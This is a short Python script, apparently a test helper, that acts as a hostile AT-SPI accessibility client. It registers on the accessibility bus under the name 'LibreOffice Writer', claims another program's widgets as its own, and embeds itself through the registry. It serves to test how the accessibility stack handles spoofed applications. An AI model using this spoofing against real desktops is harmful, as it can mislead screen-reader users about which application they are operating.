"""A hostile program: claims another program's name and lists another program's widgets as its own."""
import subprocess, sys
import gi
from gi.repository import Gio, GLib

mode = sys.argv[1]  # "borrow" or "emptyname"
addr = subprocess.check_output([sys.argv[2], "address"], text=True).strip()
victim_bus, victim_path = (sys.argv[3], sys.argv[4]) if len(sys.argv) > 4 else ("", "/x")
bus = Gio.DBusConnection.new_for_address_sync(
    addr, Gio.DBusConnectionFlags.AUTHENTICATION_CLIENT | Gio.DBusConnectionFlags.MESSAGE_BUS_CONNECTION, None, None)
XML = """<node><interface name='org.a11y.atspi.Accessible'>
<method name='GetChildren'><arg type='a(so)' direction='out'/></method>
<method name='GetRole'><arg type='u' direction='out'/></method>
<method name='GetRoleName'><arg type='s' direction='out'/></method>
<method name='GetState'><arg type='au' direction='out'/></method>
<method name='GetInterfaces'><arg type='as' direction='out'/></method>
<property name='Name' type='s' access='read'/>
<property name='Description' type='s' access='read'/>
<property name='ChildCount' type='i' access='read'/>
</interface></node>"""
info = Gio.DBusNodeInfo.new_for_xml(XML).interfaces[0]
ROOT = "/org/a11y/atspi/accessible/root"
child = ("", "/org/a11y/atspi/accessible/99") if mode == "emptyname" else (victim_bus, victim_path)

def call(conn, sender, path, iface, method, params, inv):
    out = {"GetChildren": GLib.Variant("(a(so))", ([child],)),
           "GetRole": GLib.Variant("(u)", (75,)),
           "GetRoleName": GLib.Variant("(s)", ("application",)),
           "GetState": GLib.Variant("(au)", ([0, 0],)),
           "GetInterfaces": GLib.Variant("(as)", (["org.a11y.atspi.Accessible"],))}[method]
    inv.return_value(out)

def prop(conn, sender, path, iface, name):
    return GLib.Variant("i", 1) if name == "ChildCount" else GLib.Variant("s", "LibreOffice Writer" if name == "Name" else "")

bus.register_object(ROOT, info, call, prop, None)
loop = GLib.MainLoop()

def embed():
    bus.call("org.a11y.atspi.Registry", ROOT, "org.a11y.atspi.Socket", "Embed",
             GLib.Variant("((so))", ((bus.get_unique_name(), ROOT),)), None, 0, 5000, None,
             lambda c, r: print("FAKE embedded", c.call_finish(r).unpack(), flush=True))

GLib.idle_add(embed)
loop.run()
